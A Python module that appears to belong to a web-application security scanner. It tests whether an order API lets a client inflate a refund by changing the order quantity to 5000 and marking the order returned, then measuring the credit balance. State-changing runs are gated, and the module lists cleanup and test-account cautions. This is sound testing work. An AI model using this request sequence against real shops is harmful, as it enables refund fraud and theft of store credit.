"""Balance inflation: does an order update accept a client quantity before a refund?

Same shadow-update surface as the refund capability, but the order quantity is
inflated first. A credit increase far above the product price confirms that the
refund is computed from the client-controlled quantity. State-changing, gated.
"""
from __future__ import annotations

import re

from app.capabilities._pricing import resolve_price
from app.capabilities.base import (Context, ReadyRequest, Result, dossier, ok,
                                   payload)

NAME = "balance_inflation"
CATEGORY = "BUSLOGIC"
MODE = "gated"


def _credit(ctx: Context, route: str, field: str):
    resp = ctx.get(ctx.url(route), headers=ctx.headers)
    if not ok(resp):
        return None
    body = payload(resp)
    if isinstance(body, dict):
        try:
            return float(body.get(field))
        except (TypeError, ValueError):
            return None
    return None


def run(ctx: Context) -> list[Result]:
    create = ctx.route("order_create", (r"orders?$|checkout|cart",),
                       methods=("POST",))
    update = ctx.route("order_update", (r"orders?|order",), methods=("PUT",))
    credit_route = str((ctx.profile.get("routes") or {}).get("credit_read") or "")
    product = ctx.value("product_id")
    fallback_price = float(ctx.setting("price", 0) or 0)
    quantity = int(ctx.setting("inflate_quantity", 5000) or 5000)
    threshold = float(ctx.setting("threshold", 1000) or 1000)
    status_field = ctx.field("status", "status")
    quantity_field = ctx.field("quantity", "quantity")
    returned = str(ctx.setting("returned_value", "returned"))
    credit_field = ctx.field("credit", "available_credit")
    if not create or not update or not credit_route or not product:
        return [Result(NAME, CATEGORY, "blocked",
                       "Order update surface is incomplete",
                       "profile needs order_create, order_update, credit_read "
                       "and objects.product_id")]
    steps = [
        f"POST {ctx.url(create)} product_id={product} quantity=1",
        f"PUT <order> {quantity_field}={quantity} {status_field}={returned}",
        "read the credit balance before and after",
    ]
    update_url = ctx.url(update)
    for token in ("{order_id}", "<order_id>", "{id}", "<id>"):
        update_url = update_url.replace(token, "<order-id>")
    manual = [
        ReadyRequest("POST", ctx.url(create),
                     headers={**ctx.headers,
                              "Content-Type": "application/json"},
                     body={"product_id": product, "quantity": 1}),
        ReadyRequest("PUT", update_url,
                     headers={**ctx.headers,
                              "Content-Type": "application/json"},
                     body={quantity_field: quantity, status_field: returned}),
    ]
    if not ctx.allow_state_change:
        return [dossier(
            NAME, CATEGORY, ctx,
            "Balance inflation needs order creation and refund", steps,
            "state-changing order flow withheld", requests=manual,
            expected=(f"The refund credits roughly {quantity} product prices "
                      "rather than one, because the client-supplied quantity "
                      f"is accepted (threshold {threshold})."),
            false_positive=("A 2xx without a credit increase past the "
                            "threshold is not inflation; the quantity may be "
                            "recomputed server-side from the order."),
            limits=["The POST creates a real order and the PUT changes its "
                    "quantity; clean both up.",
                    "Large quantities can look like fraud to the target's "
                    "monitoring; keep the declared test account."])]
    before = _credit(ctx, credit_route, credit_field)
    created = ctx.send("POST", ctx.url(create), headers=ctx.headers,
                       json_body={"product_id": product, "quantity": 1})
    if not ok(created):
        return [Result(NAME, CATEGORY, "blocked",
                       "Test order was not created",
                       f"POST -> {created.get('status')}", url=ctx.url(create),
                       status=int(created.get("status") or 0))]
    # Measure the refund against the balance after the order was paid for;
    # the pre-order balance would net the purchase out of the delta.
    spent = _credit(ctx, credit_route, credit_field)
    price = resolve_price(ctx, product, created, before, fallback_price)
    body = payload(created) or {}
    order_id = str(body.get("id") or body.get("order_id") or "")
    template = update
    if "{" in template or "<" in template:
        if not order_id:
            return [Result(NAME, CATEGORY, "blocked",
                           "Order id was not returned by the create call",
                           "cannot address the update route")]
        template = re.sub(r"\{[^}]+\}|<[^>]+>", order_id, template, count=1)
    updated = ctx.send("PUT", ctx.url(template), headers=ctx.headers,
                       json_body={quantity_field: quantity,
                                  status_field: returned})
    if not ok(updated):
        return [Result(NAME, CATEGORY, "blocked",
                       "Inflated order update was rejected",
                       f"PUT -> {updated.get('status')}",
                       url=ctx.url(template),
                       status=int(updated.get("status") or 0))]
    after = _credit(ctx, credit_route, credit_field)
    if spent is None or after is None:
        return [Result(NAME, CATEGORY, "candidate",
                       "Inflated update succeeded but credit could not be read",
                       "the balance change is unverified",
                       url=ctx.url(template),
                       status=int(updated.get("status") or 0))]
    refund = round(after - spent, 2)
    if refund >= threshold and (not price or refund > price):
        return [Result(
            NAME, CATEGORY, "confirmed",
            "Client-controlled quantity inflated the refund balance",
            f"quantity={quantity}, {status_field}={returned}; credit "
            f"before {before}, after order {spent}, after update {after} "
            f"(refund {refund}); threshold {threshold}",
            url=ctx.url(template),
            status=int(updated.get("status") or 0), critical=True,
            raw={"credit_before": before, "credit_after_order": spent,
                 "credit_after": after, "refund": refund, "price": price,
                 "quantity": quantity, "threshold": threshold})]
    return [Result(NAME, CATEGORY, "candidate",
                   "Inflated update did not raise the balance past the threshold",
                   f"credit after order {spent} -> {after} "
                   f"(refund {refund}, threshold {threshold})",
                   url=ctx.url(template),
                   status=int(updated.get("status") or 0),
                   raw={"credit_before": before, "credit_after_order": spent,
                        "credit_after": after, "refund": refund,
                        "price": price})]


__all__ = ["run", "NAME", "CATEGORY", "MODE"]
